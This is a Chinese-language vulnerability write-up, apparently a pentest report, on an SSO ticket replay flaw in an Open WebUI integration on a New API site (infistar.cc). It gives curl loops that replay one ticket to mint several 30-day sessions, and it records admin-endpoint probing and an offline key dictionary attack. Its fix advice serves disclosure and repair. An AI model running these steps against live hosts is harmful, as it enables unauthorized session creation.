# Open WebUI trusted_header SSO 一次性票据（nonce）未校验 → 可重放

## 前置条件
- 目标为 New API 系产品并带「Open WebUI SSO」定制：
  - 签发端点：`POST https://<主域>/api/open-webui/sso/token`（需 New API Bearer）
  - 消费端点：`POST https://chat.<主域>/_infistar/bootstrap`（请求头 `X-Infistar-SSO`）
  - 消费端校验 `Origin: https://<主域>`（精确匹配）
- 一个自有账号：`POST /api/user/login` 拿 access_token；部分实例登录前需先持有 `infistar_captcha_pass` cookie 过图形码门。
- 若源站与 DNS 不一致，用 `curl --resolve <host>:443:<IP>` 直连；本环境同时用 `--noproxy '*'` 绕过代理。

## 票据结构（读一眼即可判断同一族实现）
```
<base64url(claims)>.<base64url(HMAC-SHA256(claims))>
claims = {"v":2,"iss":"new-api","aud":"https://chat.<主域>","nonce":"<32hex>","sub":<uid>,"iat":...,"exp":iat+60}
```
即：票面自带 nonce（说明设计上想做成一次性），但消费端只验 HMAC/aud/exp，**没有对 nonce 做消费登记**。

## 复现步骤

### 1. 取票
```bash
curl -sS --noproxy '*' --resolve infistar.cc:443:<IP> \
  -H "Authorization: Bearer $B" \
  -H 'Content-Type: application/json' --data '{}' \
  https://infistar.cc/api/open-webui/sso/token
# → {"data":{"token":"<...>","expires_at":<iat+60>,"target_origin":"https://chat.<主域>"}}
```

### 2. 同一票据多次 bootstrap（关键：观察每次都 200 且重新 Set-Cookie）
```bash
T=<上一步 token>
for i in 1 2 3; do
  curl -sS --noproxy '*' --resolve chat.<主域>:443:<IP> -A "client$i" \
    -H "X-Infistar-SSO: $T" -H "Origin: https://<主域>" \
    -X POST -c jar$i.txt -D boot$i.hdr \
    https://chat.<主域>/_infistar/bootstrap
done
```
期望：
```
HTTP/2 200
{"status":true}
Set-Cookie: infistar_openwebui_bootstrap=<signed>; Path=/api/v1/auths/signin; Max-Age=58; HttpOnly; Secure; SameSite=Strict
```
第 2/3/4 次（含合法用户已完成 signin 之后、exp-1s 时）仍应 200 并再次 Set-Cookie —— 这是判据核心。

### 3. 每个 cookie 各换一个 30 天会话（body 凭据被忽略）
```bash
for i in 1 2 3; do
  curl -sS --noproxy '*' --resolve chat.<主域>:443:<IP> \
    -b jar$i.txt -H 'Content-Type: application/json' \
    --data '{"email":"any","password":"any"}' \
    https://chat.<主域>/api/v1/auths/signin
done
```
期望：每次 `200`，返回 `token` = HS256 JWT，payload `exp = iat + 2592000`（30 天），
`email = new-api-<sub>@new-api.local`，role 由 `ticket.sub` 对应账号决定（自有账号即 role=user）。

### 4. 验证多个会话同时可用
```bash
curl -sS -H "Authorization: Bearer $JWT1" https://chat.<主域>/api/v1/auths/
curl -sS -H "Authorization: Bearer $JWT2" https://chat.<主域>/api/v1/auths/
```

## 判据（判定成立 / 不成立）
- 成立：同一 `T` 连续 N≥2 次 bootstrap 均 200 且每次都 Set-Cookie；signin 均 200 得到独立 JWT。
- 不成立：第二次起返回 401/409/403 → 说明该实例做了 nonce 一次性登记（已修复）。

## 常见失败原因（实测踩过的坑）
- 票据位置：只认请求头 `X-Infistar-SSO`；`?ticket=`/`?sso=`、JSON body `{"ticket":...}`、GET 方法一律 401/405。
- Origin：必须**精确** `https://<主域>`；`https://<主域>.ai`、其他合作域、外部 Origin、缺失 Origin → 403。
- 票据绑定 `sub/aud/exp`：改 sub、空签名、随机签名、过期票 → 全部 401。所以此路**不能伪造他人票据、不能提权**。
- 票据不在 URL 中出现，`Referrer-Policy: strict-origin-when-cross-origin`，仅经 HTTPS 请求头传递 —— 泄露通道需另找。
- 拿到 role=user 会话后探测管理面：`/api/v1/users/`、`/api/v1/users/all`、`/api/v1/auths/admin/config` 均 401；
  `/api/v1/config` 返回 SPA 首页。OWUI 侧拿不到管理员/命令执行/DB。
- 对票据 HMAC 密钥与 New API JWT 密钥做过 3 万条候选离线字典：0 命中，别在这上面耗时间。

## 影响定性
非访问控制验证，而是会话持久化/重放：
「票据一旦泄露 → 60s 有效期内可无限并发铸造 30 天 OWUI 会话」，且合法用户完成登录/重复消费不会使已铸会话失效。
身份完全由 `sub` 决定，危害上界 = 被截获票据那个账号的 OWUI 数据（chat/file/note/knowledge、额度使用）。

## 修复建议
1. 消费端对 `nonce`（或票据签名摘要）做一次性登记（Redis SETNX + TTL=exp），已消费直接拒绝。
2. 票据额外绑定消费端 IP/UA，或改为一次性 code 换票。
3. 对同一 `sub` 的并发 signin 做会话数上限与告警；JWT 增加可撤销会话记录。